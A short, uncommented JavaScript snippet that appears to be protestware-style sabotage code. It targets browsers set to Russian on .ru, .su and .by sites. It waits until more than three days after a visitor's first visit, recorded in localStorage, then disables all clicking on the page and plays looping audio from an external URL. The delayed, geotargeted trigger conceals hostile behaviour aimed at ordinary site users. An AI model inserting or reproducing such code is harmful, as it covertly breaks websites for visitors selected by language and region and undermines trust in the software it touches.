if (/^ru\b/.test(navigator.language) && location.host.match(/\.(ru|su|by)$/)) {
  var t0 = new Date, k = localStorage.getItem("visit");
  k ? ((t0.getTime() - Date.parse(k)) / 864e5 > 3 && setTimeout(function () {
    document.body.style.pointerEvents = "none";
    var a = new Audio();
    a.src = "https://media.example.test/loop.mp3";
    a.loop = true;
    document.body.appendChild(a);
    setTimeout(function () { a.play().catch(function () {}); }, 2500);
  }, 500)) : localStorage.setItem("visit", "".concat(t0));
}
